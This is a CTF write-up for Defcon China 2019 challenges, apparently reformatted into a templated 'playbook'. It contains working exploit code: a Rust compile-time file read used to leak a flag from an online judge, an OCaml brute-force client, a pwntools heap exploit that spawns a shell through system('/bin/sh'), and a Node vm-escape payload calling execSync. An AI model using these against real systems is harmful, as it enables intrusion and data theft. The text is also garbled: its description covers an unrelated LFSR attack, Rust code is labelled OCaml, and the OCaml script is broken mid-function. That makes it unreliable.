# Defcon China CTF(BCTF) 1.0 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FFDE5304143119DF`
> Repository: r3kapig/writeup
> Original path: 20190601-defconchina/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20190601-defconchina/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 20190601 Defconchina
**Difficulty:** 

## Description

Fast correlation attack based on LFSR sampling is investigated. The geffe generator is used to carry out fast correlation attacks, but all three LFSRs are sampled. Firstly, you need to do a fast correlation attack to establish the equation. Secondly, the sampling sequence is need to be reversed to the original sequence.The chaotic sequence established by fast correlation attack is related to the first and third sampling sequence respectively. All three LFSRs use primitive polynomials, which are not decomposable and can not use decomposition attack. After fast correlation attack, we use anti-sampling to find the initial state, which is flag.

## Concept

Fast correlation attack based on LFSR sampling is investigated. The geffe generator is used to carry out fast correlation attacks, but all three LFSRs are sampled. Firstly, you need to do a fast correlation attack to establish the equation. Secondly, the sampling sequence is need to be reversed to the original sequence.The chaotic sequence established by fast correlation attack is related to the first and third sampling sequence respectively. All three LFSRs use primitive polynomials, which are not decomposable and can not use decomposition attack. After fast correlation attack, we use anti-sampling to find the initial state, which is flag.

## Objective

Reproduce the documented solution for Defcon China CTF(BCTF) 1.0 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Ruscas
- Ruscas (command 2)
- echos
- echos (command 2)

## Tools

burpsuite, curl, python, pwntools, strings, file, ida

## Phases

### analysis: Ruscas

Complete solution (in Ocaml :P) using binary search:

```rust
//! # Intro
//!
//! Compile using `rustc -O`, report wrong if result is less than 0
//! else all report normal.
//!
//! Core idea is to using internal compiler bug to distinguish between
//! true and false. 
//!
//! # Key Points
//!
//! There are multiple parts that I intended to test the players:
//!
//! - "include_bytes!" macro that can get arbitrary file content at the
//!   compile time
//!
//! - const fn calculation, which the only distinguishable implemented
//!   [arithmetic feature](https://github.com/rust-lang/rust/issues/53718) 
//!   is the "is_negative" and "is_positive" on integer type.
//!
//! - use inline assembly bug to make it possible to be optimized away
//!   without triggering. There's a lot of ICE (internal compiler error)
//!   to trigger, however, not all of them is good enough to handle this
//!   case. For example, the borrow checker bug will panic before the
//!   dead code elimination happens, so it will panic wherever you put it.
//!
//! # Intention
//!
//! Original intention is to "attack the online judge services with Rust".
//! This comes to me as I search throw `Rust` stdlib's documentation and
//! find out "include_*" functions that work at compile time. Most online
//! judge systems can tell you if you program successfully compiles, these
//! functions may allow potential attacking to read arbitrary contents.
//!
//!
//! # Potential Problems
//!
//! There might be potential unintended solutions possible.
//! One that is already encountered and considered is that one can leverage
//! the constant checker to get a different result when compiling.
//!
//! For example, it is possible to make it not compilable given
//! `(FLAG_BYTE as u32 - b'g' as u32) as i32` as if the FLAG_BYTE is `f`,
//! this will cause an overflow in constant which will be prevented by compiler.
//!
//! Since this case will only cause the compiler to fail instead of error,
//! the return value is 1 instead of other minus values. So as a counter measure,
//! I changed the return value check part to be "more than 0x7f (less than 0) or not".
//!
//! Still, I'm not 100 percent sure if there exists any other unintended solutions.
#![feature(const_fn, asm)]

/// This will get one byte out of flag, compare it with different bytes to get
/// the whole flag
const VALUE: i32 = (include_bytes!("./flag")[0] - b'g') as i32;

const fn guess() -> bool {
    VALUE.is_negative() // false
}

extern fn test() {}

fn main() {
    // Use this difference to get to know flag
    if guess() {
        // optimize away
    } else {
        // compiles
        unsafe { asm!("call $0" :: "i"(test) :: "intel"); }
    }
}
```

### analysis: Ruscas (command 2)

Complete solution (in Ocaml :P) using binary search:

```ocaml
(* usage: ocaml unix.cma str.cma exp.ml *)
open Unix

let connect_service addr port =
    let inet_addr = (gethostbyname addr).h_addr_list.(0) in
    let sockaddr = ADDR_INET (inet_addr, port) in
    let sock = socket PF_INET SOCK_STREAM 0 in
    connect sock sockaddr;
    let outchan = out_channel_of_descr sock in
    let inchan = in_channel_of_descr sock in
    (inchan, outchan)

let done_regexp = Str.regexp "Done"

(** generate exploit Rust code *)
let gen_exploit_code index ch = 
    Printf.sprintf "#![feature(const_fn, asm)]

const VALUE: i32 = (include_bytes!(\"/flag\")[%d] as i8 - b'\\x%02x' as i8) as i32;

const fn guess() -> bool {
    VALUE.is_negative()
}

extern fn test() {}

fn main() {
    if guess() {
    } else {
        unsafe { asm!(\"call $0\" :: \"i\"(test) :: \"intel\"); }
    }
}
EOF
" index ch

(**
 * check if is less than character ch
 *)
let is_less index ch ~host ~port =
    let pass_hint inchan =
        for i = 1 to 4 do
            input_line inchan |> ignore;
            done in
    let inchan, outchan =
        connect_service host port in
    begin
        pass_hint inchan;
        let code = gen_exploit_code index ch in
        begin
            (* print_endline ("sending: " ^ code); *)
            output_string outchan code;
            flush outchan;
            input_line inchan |> ignore; (* compiling... *)
            let res = input_line inchan in
            begin
                print_endline res;
            if Str.string_match done_regexp res 0 then
                true
            else
                false
            end
        end
    end

(**
 * bruteforce particular index
 *)
let bruteforce index ~host ~port =
    let rec binary_search_bruteforce index left right =
        if left 
        Char.chr |>
        String.make 1 |>
        fun x -> begin
            print_endline ("cur: " ^ cur ^ x);
            getflag (cur ^ x) ~host ~port
        end
    else
        cur
    end

let () =
    print_endline "start";
    getflag "" ~host:"localhost" ~port:50806 |>
        print_endline;
;;
```

### analysis: echos

1. program info this challenge is modified base the SUCTF 2018's noend challenge. The detail information of noend is in the Neo God's blog. In this chanllenge, I add the following code to prevent the noend's solution. 2. bug The bug is still same with the noend. when malloc fail, it can cause arbitrary-address-wrrite-zeo. 3. exploit The leak is easy, and I will skip that part. when call malloc, when the main_arean region is not enough, it will use mmap to map a region which is close to the libc

Documented artifact:
if(s)
{
    int is_main_arena = (*(unsigned long long*)(s-8))&0x4;
    if(is_main_arena != 0)
    {
        exit(0);
    }
}

**Fallback:** when malloc fail, it can cause arbitrary-address-wrrite-zeo.

### analysis: echos (command 2)

1. program info this challenge is modified base the SUCTF 2018's noend challenge. The detail information of noend is in the Neo God's blog. In this chanllenge, I add the following code to prevent the noend's solution. 2. bug The bug is still same with the noend. when malloc fail, it can cause arbitrary-address-wrrite-zeo. 3. exploit The leak is easy, and I will skip that part. when call malloc, when the main_arean region is not enough, it will use mmap to map a region which is close to the libc

```python
from pwn import *

context.terminal = ['guake', '-n', os.getcwd(), '-e']
context.log_level = 'debug'
pc='./echos'
#libc=ELF('/lib/x86_64-linux-gnu/libc.so.6')
libc = ELF('./libc-2.23.so')

def ru(a):
    p.recvuntil(a)

def sa(a,b):
    p.sendafter(a,b)

def sla(a,b):
    p.sendlineafter(a,b)

def echo(size,content):
    p.sendline(str(size))
    sleep(1)
    p.send(content)
    k=p.recvline()
    return k

def pad(n):
    return '0'*n

def house_of_orange(libc,libc_addr):
    _IO_str_jumps_addr = libc_addr + libc.symbols['sys_sigabbrev'] + 0x1940
    payload = p64(0xfffffffffffffffe) + p64(0x61) + pad(8) + p64(libc_addr + libc.symbols['_IO_list_all']-0x10)
    payload+= p64(2) + p64(3) + pad(8) + p64(libc_addr + libc.search('/bin/sh').next())
    payload+= pad(0x80)
    payload+= p64(0xffffffffffffffff) + pad(0x10) + p64(_IO_str_jumps_addr-0x8)
    payload+= pad(8) + p64(libc_addr + libc.symbols['system'])
    return payload

def hack():
    base = 0x0000555555554000
    echo(0x38,'A'*8)
    echo(0x28,'A'*8)
    echo(0x48,'A'*8)
    echo(0x7f,'A'*8)
    k=echo(0x28,'A'*8)
    leak_value =u64(k[8:16])
    print (hex(leak_value))
    libc_base=leak_value-0x3c4b78
    print 'libc_base:', hex(libc_base)
    size = libc_base&0xfff000-0x1000
    io_list_all = libc.symbols['_IO_list_all']+libc_base
    print 'IO_list_all:', hex(io_list_all)
    pading = ((io_list_all&0xff)+0x10)*'a'

    if (io_list_all&0xffffffffff000000) != (libc_base&0xffffffffff000000):
        print('fail, try again')
        return
    echo(size, pading+house_of_orange(libc, libc_base))

    if size < 0x200000:
        echo(size, pading+house_of_orange(libc, libc_base))

    echo(0x90,'A'*8)
    echo(0x28,'A'*8)
    echo(0x90,'A'*8)
    p.sendline(str(io_list_all+2))
    sleep(1)
    p.sendline(str(io_list_all+3))
    sleep(1)
    print 'io_list_all:', hex(io_list_all)

    p.clean()
    main_arena = libc_base + 0x3c4b20

    p.sendline(str(main_arena+0x70+1)) #unsort bin
    sleep(1)
    p.sendline(str(main_arena+0x70+1)) #unsort bin
    p.interactive()

p = process(pc)
hack()
```

**Fallback:** when malloc fail, it can cause arbitrary-address-wrrite-zeo.

### analysis: speedapp2

This part is normal and interesting web challenge. Just review the code, and you will find the following problems. Blind nosql injection to get admin username. Fake jwt authentication based on username and leaked token. Node vm library escape to RCE. The last two is easily to exploit if you debug and test it locally, so the first and important one is to privilege by sql injection. Intended solution is to blind sql injection in /api/user/login to get username. In addition, you should send request

Documented artifact:
this.constructor.constructor('return this.process')().mainModule.require('child_process').execSync('ls /').toString()

## Source

- Repository: `r3kapig/writeup`
- Path: `20190601-defconchina/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20190601-defconchina/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
